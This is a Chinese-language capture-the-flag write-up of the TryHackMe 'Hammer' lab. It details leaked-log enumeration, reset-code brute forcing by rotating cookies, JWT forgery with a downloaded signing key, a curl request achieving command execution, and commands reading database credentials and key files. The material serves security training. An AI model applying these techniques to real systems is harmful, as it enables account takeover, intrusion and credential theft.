---
title: hammer Writeups
---

# Hammer (THM)

## 攻击路径

#### 源码线索扫目录拿到邮箱，爆破验证码重置密码登录；拿到 JWT，下载密钥伪造 admin 权限 token；请求带上登录 cookie + 伪造 JWT，实现命令执行。

### 四个关键突破点

| #   | 突破口                                  | 弱点类型                    |
| --- | --------------------------------------- | --------------------------- |
| 1   | `hmr_logs/error.logs` 可下载            | 敏感文件暴露                |
| 2   | 验证码限速只认 cookie，换 cookie 即重置 | 限速可绕过                  |
| 3   | `188ade1.key` 与页面同目录可直接下载    | 密钥文件暴露 + 客户端硬编码 |
| 4   | `kid` 参数直接当文件路径                | 路径穿越 / 签名密钥可控     |

## 详细过程

---

## 1. 源码泄露 → 目录扫描

首页源码泄露目录命名规范：

```html
<!-- Dev Note: Directory naming convention must be hmr_DIRECTORY_NAME -->
```

按 `hmr_` 前缀构造字典扫描，命中 4 个目录：

| 目录         | 内容                |
| ------------ | ------------------- |
| `hmr_css`    | bootstrap.min.css   |
| `hmr_js`     | jquery-3.6.0.min.js |
| `hmr_images` | hammer.webp         |
| `hmr_logs`   | **error.logs**      |

![](images/8c03db6bb6deffca2e2e01aa29a5e2733f71f6c8.png)

## 2. 日志泄露 → 有效邮箱

`/hmr_logs/error.logs` 内容：

```
user tester@hammer.thm: authentication failure for "/restricted-area": Password Mismatch
user tester@hammer.thm: authentication failure for "/admin-login": Invalid email address
```

获得有效账号 `tester@hammer.thm`。

![](images/75396ef3565f211e0e2514530f3def63112e0fba.png)

## 3. 密码重置 → 4 位验证码

`reset_password.php` 提交邮箱后进入验证码页，需要 4 位数字码。

![](images/698e5cf646ee01e3abf787c509548c1b398bb7e6.png)

![](images/66c324940f5e1b8612f2fbeb4c0c9e1e9b48cca7.png)

### 限速机制

![](images/e6ead5a8fbef83d8cd865844f4d0d0e099df1814.png)

同 session 每发一个请求，响应头递减：

```
Rate-Limit-Pending: 9 → 8 → 7 ... → 0
```

- 起始 9，`POST email` 建会话后每请求 -1
- 归 0 后继续发 → body 变成 `Rate limit exceeded. Please try again later.`
- **换新 cookie 计数重置回 9**

### 爆破思路

4 位码共 10000 种，每 cookie 可试 9 次 → 约 1112 个 session。批量领 cookie 后一个 cookie 打 9 个码，用完换下一个。

### 命中判据（状态码全 200，只能看 body）

固定 `s=1` 后实测三种响应：

| 分支       | 长度     | 特征                                                         |
| ---------- | -------- | ------------------------------------------------------------ |
| 验证码正确 | **2189** | `<h3>Reset Your Password</h3>` + `name="new_password"`       |
| 验证码错误 | **2198** | `Invalid or expired recovery code!` + `name="recovery_code"` |
| 被锁       | **44**   | `Rate limit exceeded. Please try again later.`               |

> 注意：`s` 参数完全无关紧要，任意值都被接受，纯噪音。

![](images/ab047e62482c1287536ded233174c9d5e104b01a.png)

## 4. 浏览器改密

拿到 cookie 后放进浏览器：

1. 打开站点，F12 → Application → Cookies → 改 `PHPSESSID`
2. 访问 `/reset_password.php` → 直接是 `Reset Your Password` 表单
3. 填新密码提交 → 页面变 `Login` → 登录

![](images/9317d045ed3b1d8bab2373ea8fa6d737886a9df6.png)

### 自动登出问题

`dashboard.php` 源码：

```js
function getCookie(name) {
    const value = `; ${document.cookie}`;
    const parts = value.split(`; ${name}=`);
    if (parts.length === 2) return parts.pop().split(';').shift();
}

function checkTrailUserCookie() {
    const trailUser = getCookie('persistentSession');
    if (!trailUser) {
        window.location.href = 'logout.php';
    }
}
setInterval(checkTrailUserCookie, 1000);
```

每秒检查 `persistentSession` cookie，不存在就跳 logout。直接用抓包工具操作可绕过。

## 5. JWT 密钥泄露

dashboard 页面 JS 里硬编码 JWT：

```
kid = /var/www/mykey.key
role = "user"
```

同级目录 `188ade1.key` 可直接下载：

```
56058354efb3daa97ebab00fabd7a7d7
```

![](images/22442bcc5d7cf9a5d969241484f30e1e339cffd9.png)

![](images/8bc24579adcd0c31e35f69539371208129ce9486.png)

![](images/ed55ecdcfcb9876fae65730fcee9d45b0421a3ff.png)

![](images/8f8dd8b36f8cbc985b0d1b02d7a97850a8082221.png)

### kid 路径确认

JWT 里 `kid` 指向 `/var/www/mykey.key`，但实际密钥是 `188ade1.key`，需要猜路径：

```
/var/www/html/域名/   → Key file not found
/var/www/html/         → Signature verification failed  ← 命中
/var/www/              → 存在但非该文件
```

最终确认：**`/var/www/html/188ade1.key`**

![](images/ec2975dab66ff006db08a717f7cb42b75e511808.png)

![](images/14d0ab2ce82a0df639a44596fde46b922437ba3c.png)

用该 key 作 HMAC-SHA256 密钥，把 `role` 改成 `admin` 重签 JWT。

![](images/fe5ec4e26d3a03f05b4f5f8379a40e4faf52da41.png)

## 6. 双重校验绕过

`execute_command.php` 入口源码：

```php
if (!isset($_SESSION['user']) || !isset($_COOKIE['persistentSession'])) {
    header('Location: logout.php');
}
```

即 **先认证（PHPSESSID）再授权（JWT）**，两者缺一不可，且必须带 `persistentSession`（值为 `no` 即可，代码只 `isset` 不看值）。只用 `Authorization` 头会被直接踢回 logout。

```bash
curl -s -X POST 'http://10.145.188.136:1337/execute_command.php' \
  -H 'Cookie: PHPSESSID=<SID>; persistentSession=no' \
  -H 'Authorization: Bearer <admin JWT>' \
  -H 'Content-Type: application/json' \
  -d '{"command":"id"}'
```

成功返回：

```json
{"output":"uid=33(www-data) gid=33(www-data) groups=33(www-data)\n"}
```

![](images/14c19e5aa116928acd92d47a1d99497998e6a9d4.png)

### 权限差异（源码逻辑）

```php
if ($role === 'user' && ($command === 'ls' OR $command === 'cat composer.json')) {
    $output = shell_exec($command);
} elseif ($role === 'admin') {
    $output = shell_exec($command);
} else {
    echo json_encode(['error' => 'Command not allowed']);
}
```

- `user` 角色：**字符串精确匹配**，只有 `ls` 和 `cat composer.json` 能过
- `admin` 角色：任意命令

所以 `ls;id`、`ls|id`、`ls -la` 全部失败是精确匹配导致的，不是过滤。

![](images/f68ac6c4e9f02f1c9988c28fb6bc30f0200e55e8.png)

![](images/eb0c2d11a84fb3c16e2566179c5153137e4358b2.png)

## 7. 提权（可选）

命令执行后为 `www-data`，进一步侦察：

```bash
ls -la /var/www/html          # 目录 777，文件属主 ubuntu
cat /var/www/html/config.php  # MySQL root:root@123
cat /var/www/mykey.key        # 29ac9cb7427cd58072a501db75daa241
cat /home/ubuntu/flag.txt     # THM{RUNANYCOMMAND1337}
cat /home/ubuntu/test.sh      # 随机创建 sudo 用户 qathm 的脚本
mysql -uroot -proot@123 -e 'select * from users.users'
```

数据库 `users.users` 表：

```
id  name  email              password  role  isadmin
1   Thor  tester@hammer.thm  123456    user  0
```

`/root` 不可读，`/etc/shadow` 不可读，无 SUID 提权点，`www-data` 无 sudo。靶场主要目标在 `/home/ubuntu/flag.txt`。

## Flags

| Flag                     | 位置                    |
| ------------------------ | ----------------------- |
| `THM{AuthBypass3D}`      | dashboard 页面          |
| `THM{RUNANYCOMMAND1337}` | `/home/ubuntu/flag.txt` |
